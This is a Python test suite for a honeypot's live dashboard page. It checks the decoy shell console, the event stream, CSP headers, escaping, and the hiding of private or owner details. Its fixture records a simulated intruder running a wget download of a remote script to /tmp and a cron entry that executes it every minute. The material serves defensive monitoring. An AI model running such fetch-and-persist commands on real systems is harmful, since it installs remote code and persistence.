"""/live is a design F shell page (pages_live.py): the decoy shell console from /api/screen, the event
stream and the replay globe, inside the shared sidebar, under the strict CSP, with no owner credit.

The old dashboard template (static/index.html) is no longer served at /live; its owner credit must
not reach any page. A visitor's address is shown in full and linked through the key the server
minted (/ip/{key}); a hidden address, its /24 and private space are never on the page.
"""
import asyncio
import json
import os
import re
import tempfile
import time
import unittest
from pathlib import Path
from unittest import mock

from fastapi.testclient import TestClient

from uninvited import hardening, pages_live, routes
from uninvited.app import Hub, build_app
from uninvited.core import Config, Knock
from uninvited.feeds import FeedCache
from uninvited.identity import Identity
from uninvited.keys import KeyMint
from uninvited.store import Store

ROOT = Path(__file__).resolve().parent.parent
NOW = int(time.time())
SRC = "45.33.32.77"
HIDDEN = "203.0.113.45"
NEIGHBOUR = "203.0.113.46"
PRIVATE = "192.168.1.50"
OWNER = {"url": "https://feeds.example.net/", "title": "Doorstep", "owner": "Ahmad Mesto",
         "owner_title": "Analyst", "owner_url": "https://ahmadmesto.com"}


def shell(store, ip, ts, steps, iso="DE", country="Germany"):
    k = Knock(proto="TNET", ip=ip, port=23, ts=ts, username="root", password="root")
    k.iso, k.country = iso, country
    k.detail = {"emulated": "linux-shell", "shell": steps}
    k.lines = [("shell", s["cmd"]) for s in steps]
    store.record(k)


def step(cmd, out="", **kw):
    return {"cmd": cmd, "out": out, "honey": False, "prompt": "root@mail:~#", **kw}


class Socket:
    """A WebSocket client as Hub.publish sees one: it keeps what it was sent."""

    def __init__(self):
        self.sent = []

    async def send_text(self, text):
        self.sent.append(json.loads(text))


class LivePage(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        global NOW
        NOW = int(time.time())          # read when the class runs, not when the suite imports it
        db = os.path.join(tempfile.mkdtemp(), "t.db")
        cls.cfg = Config({"database": db,
                          "services": [{"proto": p, "port": port} for p, port in
                                       (("SSH", 22), ("TNET", 23), ("IIS", 8086), ("HTTP", 80))],
                          "dashboard": {"hide": [HIDDEN]}, "site": OWNER})
        cls.store = Store(db)
        shell(cls.store, SRC, NOW - 40, [
            step("uname -a", "Linux mail 5.15.0"),
            step("wget http://198.51.100.9/x.sh", "", fetch=[{"tool": "wget", "url": "hxxp://198.51.100[.]9/x.sh", "file": "/tmp/x.sh"}]),
            step("crontab -l", "", persist=[{"kind": "cron", "what": "* * * * * /tmp/x.sh"}]),
        ])
        for ip in (HIDDEN, NEIGHBOUR, PRIVATE):
            shell(cls.store, ip, NOW - 300, [step("whoami", "root")])
        cls.feeds = FeedCache(db, ident=Identity.from_cfg(cls.cfg))
        cls.feeds.refresh()
        cls.client = TestClient(build_app(cls.cfg, cls.store, Hub(cls.cfg, cls.store), cls.feeds))
        cls.mint = KeyMint(cls.store)
        cls.r = cls.client.get("/live", headers={"Accept": "text/html"})

    @classmethod
    def tearDownClass(cls):
        cls.store.close()

    def test_live_is_a_shell_page(self):
        r = self.r
        self.assertEqual(r.status_code, 200)
        self.assertTrue(routes.BY_NAME["live"].shell)
        self.assertIn('<a class="skip" href="#main">', r.text)
        self.assertIn('class="side', r.text)                       # the shared sidebar
        self.assertIn(f'href="{routes.url_for("home")}"', r.text)  # a way back to the main site
        self.assertEqual(r.text.count("<h1"), 1)
        self.assertIn('<link rel="canonical" href="https://feeds.example.net/live">', r.text)
        self.assertIn(hardening.CSP_SHELL, r.headers.get_list("content-security-policy"))
        self.assertNotIn('data-view="intel"', r.text)               # not the old dashboard
        self.assertNotIn('wordmark">UNINVITED', r.text)
        self.assertNotIn(" style=", r.text)
        self.assertIsNone(re.search(r"<script(?![^>]*\b(src|type=\"application/json\")=?)", r.text))

    def test_no_owner_name_anywhere(self):
        for text in (self.r.text, self.client.get("/api/screen").text):
            for bad in ("Ahmad", "Mesto", "ahmadmesto", "Designed and run by", "sensor-acct", "10.66."):
                self.assertNotIn(bad, text)

    def test_the_console_shows_the_intruder_in_full_with_a_key_link(self):
        t = self.r.text
        key = self.mint.key(SRC)
        self.assertIn("Visitor connected", t)
        self.assertIn('class="term lv-term is-live"', t)
        self.assertIn(f'<a class="who" href="/ip/{key}"><span class="mono">{SRC}</span></a>', t)
        self.assertIn("uname -a", t)
        self.assertIn("Linux mail 5.15.0", t)
        self.assertIn("[fetch: wget hxxp://198.51.100[.]9/x.sh to /tmp/x.sh]", t)
        self.assertIn("[added a cron entry: * * * * * /tmp/x.sh]", t)
        self.assertNotIn('href="hxxp', t)
        self.assertNotIn('href="http://198', t)
        for ip in (HIDDEN, NEIGHBOUR, PRIVATE):
            self.assertNotIn(ip, t)

    def test_api_screen_carries_the_visitor_key(self):
        d = self.client.get("/api/screen").json()
        self.assertEqual(d["session"]["ip"], SRC)
        self.assertEqual(d["session"]["vkey"], self.mint.key(SRC))

    def test_the_stream_and_globe_are_on_the_page(self):
        t = self.r.text
        self.assertIn('id="lv-list"', t)
        self.assertIn('data-ws="/ws"', t)
        self.assertIn('data-globe data-events="live-globe-data"', t)
        self.assertIn('"sensor":null', t)                            # no arcs to any home point
        self.assertIn(SRC, t[t.index('id="lv-list"'):])

    def test_assets_follow_the_text_rules(self):
        js = (ROOT / "static" / "ds" / "live.js").read_text(encoding="utf-8")
        css = (ROOT / "static" / "ds" / "live.css").read_text(encoding="utf-8")
        py = (ROOT / "uninvited" / "pages_live.py").read_text(encoding="utf-8")
        self.assertNotIn("innerHTML", js)
        self.assertNotIn("insertAdjacentHTML", js)
        self.assertIn("visibilitychange", js)
        for text in (js, css, py):
            self.assertNotIn("—", text)
            self.assertNotIn("\r\n", text)
        for path in pages_live.CSS + pages_live.JS:
            self.assertEqual(self.client.get(path).status_code, 200, path)



class LiveKeysAndSpeed(unittest.TestCase):
    """New attackers' rows are linked, and nobody waits for a console build. Each test has its own store."""

    def setUp(self):
        db = os.path.join(tempfile.mkdtemp(), "t.db")
        self.cfg = Config({"database": db,
                           "services": [{"proto": p, "port": port} for p, port in
                                        (("SSH", 22), ("TNET", 23), ("IIS", 8086), ("HTTP", 80))],
                           "dashboard": {"hide": [HIDDEN]}, "site": OWNER})
        self.store = Store(db)
        self.addCleanup(self.store.close)
        shell(self.store, SRC, int(time.time()) - 40, [step("uname -a", "Linux mail 5.15.0")])
        self.feeds = FeedCache(db, ident=Identity.from_cfg(self.cfg))
        self.feeds.refresh()
        self.mint = KeyMint(self.store)

    def test_the_websocket_row_carries_a_key_for_a_new_attacker(self):
        """Hub.publish gives every shown address its key, a new one included, with no database write on
        the fan-out: the key is written a moment later in a batch. Hidden, neighbour and private
        addresses never get one, and nothing is written for them."""
        hub = Hub(self.cfg, self.store)
        c = TestClient(build_app(self.cfg, self.store, hub, self.feeds))
        ws = Socket()
        hub.clients.add(ws)
        fresh = "45.33.32.201"
        shell(self.store, fresh, int(time.time()), [step("id", "uid=0(root)")])
        expect = self.mint._derive(fresh)
        def rows():
            return {r["ip"] for r in self.store._all("SELECT ip FROM ip_key")}
        self.assertNotIn(fresh, rows())

        async def go():
            for ip in (fresh, HIDDEN, NEIGHBOUR, PRIVATE):
                k = Knock(proto="TNET", ip=ip, port=23, ts=int(time.time()), username="root", password="root")
                k.iso, k.country = "DE", "Germany"
                k.detail = {"emulated": "linux-shell", "shell": [step("id", "uid=0(root)")]}
                await hub.publish(k, {})
            for ip in (HIDDEN, NEIGHBOUR, PRIVATE, "not an address"):
                self.assertIsNone(hub.live_key(ip), ip)
            self.assertNotIn(fresh, rows())                          # not written on the fan-out
            await asyncio.sleep(1.5)                                 # the batch write, and the console rebuild
        asyncio.run(go())
        self.assertEqual([m["data"]["ip"] for m in ws.sent], [fresh])
        self.assertEqual(ws.sent[0]["data"]["vkey"], expect)
        self.assertIn(fresh, rows())
        for ip in (HIDDEN, NEIGHBOUR, PRIVATE):
            self.assertNotIn(ip, rows())
        self.assertEqual(self.mint.ip_for(expect), fresh)
        self.assertEqual(c.get(f"/ip/{expect}", headers={"Accept": "text/html"}).status_code, 200)
        # the shell command rebuilt the console in the background, without waiting for the timer
        self.assertEqual(hub.reads.peek(("screen", True))["session"]["ip"], fresh)

    def test_no_request_waits_for_a_console_build_once_one_exists(self):
        """/live, /api/screen and /api/shell-now are served the last build at once; a stale one starts
        a rebuild in the background, and a rebuild that fails or hangs never reaches a visitor."""
        hub = Hub(self.cfg, self.store)
        c = TestClient(build_app(self.cfg, self.store, hub, self.feeds))
        self.assertEqual(c.get("/live", headers={"Accept": "text/html"}).status_code, 200)    # the first build
        key = ("screen", True)
        built = hub.reads.peek(key)
        self.assertIsInstance(built, dict)
        calls = []

        def slow(*a, **kw):
            calls.append(1)
            time.sleep(2)
            raise RuntimeError("a build no visitor may wait for")
        with mock.patch("uninvited.screen.build", side_effect=slow):
            hub.reads._items[key] = (time.monotonic() - 3600, built)                 # long past its ttl
            for path in ("/live", "/api/screen", "/api/shell-now", "/live"):
                t = time.monotonic()
                r = c.get(path, headers={"Accept": "text/html"})
                self.assertEqual(r.status_code, 200, path)
                self.assertLess(time.monotonic() - t, 1.0, path)
            self.assertIn("uname -a", c.get("/api/screen").text)
            self.assertIs(hub.reads.peek(key), built)
            self.assertLessEqual(len(calls), 1)                                         # one rebuild at a time
        time.sleep(2.2)                                                                 # let the failed rebuild end


class LiveTemplate(unittest.TestCase):
    def test_render_escapes_and_links_only_minted_keys(self):
        d = {"machine": {"host": "mail", "os": "Ubuntu", "prompt": "root@mail:~#"}, "state": "idle",
             "commands": 1, "sessions": 2, "honey": 0,
             "session": {"ip": "45.33.32.9", "country": "Germany", "first_ts": NOW, "last_ts": NOW,
                         "vkey": "not a key", "lines": [{"ts": NOW, "cmd": "<b>x</b>", "out": ""}]}}
        html = pages_live.console_html(d)
        self.assertIn("&lt;b&gt;x&lt;/b&gt;", html)
        self.assertIn("Nobody on now", html)
        self.assertNotIn("/ip/not a key", html)
        self.assertIn('<span class="who"><span class="mono">45.33.32.9</span></span> (Germany), 1 command.', html)


if __name__ == "__main__":
    unittest.main()


class SummaryTests(unittest.TestCase):
    """The paragraph above the console says plainly what it shows."""

    def answer(self, state):
        from uninvited import pages_live as pl
        line = {"ts": 1797300000, "cmd": "uname -a", "out": "", "honey": False}
        d = {"state": state, "commands": 1, "sessions": 3, "machine": {"via": "TNET", "prompt": "root@mail:~#"},
             "session": {"ip": "45.33.32.9", "iso": "DE", "country": "Germany", "first_ts": 1797300000,
                         "last_ts": 1797300000, "lines": [line], "vkey": "abcdefghijklmnop"}}
        return pl.summary_html(d)

    def test_a_replay_says_so(self):
        out = self.answer("idle")
        self.assertIn("This is the last session, replayed", out)
        self.assertIn("logged in over Telnet", out)
        self.assertIn('href="/ip/abcdefghijklmnop"', out)
        self.assertIn("1 command", out)

    def test_someone_on_now_says_so(self):
        out = self.answer("live")
        self.assertIn("right now", out)
        self.assertIn("as they are typed", out)
        self.assertNotIn("replayed", out)

    def test_the_globe_and_stream_come_before_the_console(self):
        from uninvited import pages_live as pl
        body = pl.live_body(None, {})
        self.assertLess(body.index("lv-globe"), body.index('id="lv-term"'))
        self.assertLess(body.index("lv-stream"), body.index('id="lv-term"'))
